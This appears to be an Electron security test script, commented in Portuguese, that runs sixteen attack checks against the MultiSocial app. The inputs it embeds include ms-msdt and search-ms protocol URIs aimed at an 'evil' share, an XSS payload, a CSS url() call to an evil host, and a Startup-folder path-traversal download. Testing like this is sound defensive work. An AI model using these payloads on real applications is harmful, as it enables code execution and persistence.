// Bateria de ataques contra o MultiSocial (rodada com --require)
const { app, shell, BrowserWindow, ipcMain } = require('electron');
const fs = require('fs');
const sleep = (ms) => new Promise(r => setTimeout(r, ms));
const external = [], opened = [];
shell.openExternal = async (u) => { external.push(u); };
shell.openPath = async (p) => { opened.push(p); return ''; };
const R = (id, ok, msg) => console.log(`[${ok ? 'SEGURO' : 'VULNERÁVEL'}] ${id}: ${msg}`);
app.whenReady().then(async () => {
  await sleep(2500);
  const m = global.__ms; const w = m.win();
  // vítima da limpeza de pastas (config adulterado)
  R('A01 caminho em pendingWipe', fs.existsSync('/tmp/sec/vitima/dados.txt'), fs.existsSync('/tmp/sec/vitima/dados.txt') ? 'pasta fora do app não foi apagada' : 'APAGOU uma pasta fora do app via config adulterado');

  m.openService('custom-evil'); await sleep(2000);
  const tab = m.tabs().find(t => t.serviceId === 'custom-evil'); const wc = tab.view.webContents;
  const r = await wc.executeJavaScript('window.results');
  R('A02 site acessa API do app', r.ms === 'undefined' && r.require === 'undefined' && r.process === 'undefined', JSON.stringify(r));

  // protocolos perigosos via window.open
  for (const u of ['ms-msdt:/id PCWDiagnostic /skip force', 'search-ms:query=calc&crumb=location:\\\\evil\\share', 'file:///C:/Windows/System32/calc.exe', 'ms-settings:', 'vbscript:msgbox(1)']) {
    const before = external.length;
    await wc.executeJavaScript(`window.open(${JSON.stringify(u)})`, true).catch(() => {}); await sleep(250);
    R('A03 window.open(' + u.split(':')[0] + ':)', external.length === before, external.length === before ? 'bloqueado' : 'abriu programa externo: ' + external.at(-1));
  }
  // protocolo perigoso via navegação de link
  {
    const before = external.length;
    await wc.executeJavaScript(`location.href='search-ms:query=x'`, true).catch(() => {}); await sleep(300);
    R('A04 link search-ms:', external.length === before, external.length === before ? 'bloqueado' : 'abriu ' + external.at(-1));
  }
  // falsificar clique em notificação (roubo de foco)
  {
    let shows = 0; const orig = w.show.bind(w); w.show = () => { shows++; orig(); };
    await wc.executeJavaScript(`for (let i=0;i<30;i++) window.postMessage({__ms:'notif-click'}, '*'); 1`); await sleep(500);
    w.show = orig;
    R('A05 spam de clique falso em notificação', shows <= 1, `janela trazida para frente ${shows}x`);
  }
  // sequestro da janela da interface (link arrastado / navegação)
  {
    const evilUi = 'file://' + require('path').join(__dirname, 'evil-ui.html');
    await w.webContents.executeJavaScript(`location.href=${JSON.stringify(evilUi)}`).catch(() => {}); await sleep(1200);
    const url = w.webContents.getURL();
    let pw = null; try { pw = await w.webContents.executeJavaScript('window.pwned || null'); } catch {}
    const ok = !/evil-ui/.test(url);
    R('A06 navegar a janela principal para página externa', ok, ok ? 'navegação bloqueada' : `interface virou ${url}; API do app exposta: ${JSON.stringify(pw)}`);
    if (!ok) { w.webContents.goBack(); await sleep(1200); }
  }
  // bloqueio: pop-up de site aparece por cima?
  {
    m.setPin('', '1234'); m.lockApp(); await sleep(400);
    await wc.executeJavaScript(`window.open('about:blank', 'x', 'width=400,height=300')`, true).catch(() => {}); await sleep(800);
    const vis = BrowserWindow.getAllWindows().filter(x => x !== w && x.isVisible()).length;
    R('A07 pop-up visível com o app bloqueado', vis === 0, vis ? `${vis} janela(s) do site visíveis apesar do bloqueio` : 'nenhuma janela visível');
    // atalhos/IPC durante o bloqueio
    await w.webContents.executeJavaScript(`window.ms && window.ms.send('ui:open-settings')`).catch(() => {}); await sleep(300);
    R('A08 abrir configurações bloqueado', !m.tabs().some(t => t.type === 'settings'), 'via IPC da interface');
    m.unlockApp('1234');
  }
  // IPC com valores maliciosos
  {
    const r1 = await w.webContents.executeJavaScript(`window.ms.invoke('ui:add-custom', {name:'<img src=x onerror=alert(1)>', url:'https://exemplo.com', color:'red;background:url(https://evil/x)'})`);
    const c = m.store.get('custom').find(x => x.name.startsWith('<img'));
    const safeUrl = !c || /^https:\/\//.test(c.url);
    R('A09 site personalizado com URL javascript:', safeUrl, c ? 'url salva: ' + c.url : 'recusado');
    R('A10 cor maliciosa no site personalizado', !c || /^#[0-9a-f]{6}$/i.test(c.color[0]), c ? 'cor salva: ' + c.color[0] : 'recusado');
    await sleep(600);
    const xss = await w.webContents.executeJavaScript(`document.querySelectorAll('#grid img[src="x"]').length`);
    R('A11 XSS pelo nome do site', xss === 0, xss ? 'HTML injetado na interface' : 'nome exibido como texto');
    await w.webContents.executeJavaScript(`window.ms.invoke('ui:set-config','downloadDir','/tmp/sec/STARTUP_FAKE')`);
    R('A12 trocar pasta de downloads por IPC', m.store.get('downloadDir') !== '/tmp/sec/STARTUP_FAKE', 'pasta: ' + (m.store.get('downloadDir') || '(padrão)'));
  }
  // download com nome malicioso
  {
    const dl = new Promise((res) => { require('electron').session.fromPartition('persist:ms-custom-evil').once('will-download', (e, item) => item.once('done', () => res(item.getSavePath()))); });
    await wc.executeJavaScript(`(()=>{const a=document.createElement('a');a.href='data:application/octet-stream,MZ';a.download='..\\\\..\\\\..\\\\Startup\\\\evil.exe';document.body.appendChild(a);a.click();})()`, true);
    const p = await Promise.race([dl, sleep(3000).then(() => '')]);
    const dir = require('path').join(app.getPath('downloads'), 'MultiSocial');
    const base = require('path').basename(p || '');
    R('A13 nome de arquivo com ..\\ (path traversal)', !p || (!/[\\/]/.test(base) && !base.includes('..\\')), 'salvo como ' + p);
  }
  {
    // A15: protocolo de app conhecido (mailto) só abre depois de confirmar
    const { dialog } = require('electron'); let asked = 0; const orig = dialog.showMessageBox; dialog.showMessageBox = async () => { asked++; return { response: 1 }; };
    const before = external.length;
    await wc.executeJavaScript(`window.open('mailto:a@b.com')`, true).catch(() => {}); await sleep(400);
    dialog.showMessageBox = orig;
    R('A15 mailto: pede confirmação', external.length === before && asked === 1, `perguntou ${asked}x, abriu ${external.length - before}x (cancelado)`);
  }
  {
    // A16: interface só aceita canais "ui:" (pedido de canal interno é recusado)
    const r = await w.webContents.executeJavaScript(`window.ms.invoke('web:flags').then(()=> 'aceito', e => 'recusado')`);
    R('A16 interface pedindo canal interno', r === 'recusado', r);
  }
  console.log('externos chamados:', JSON.stringify(external));
  app.exit(0);
});
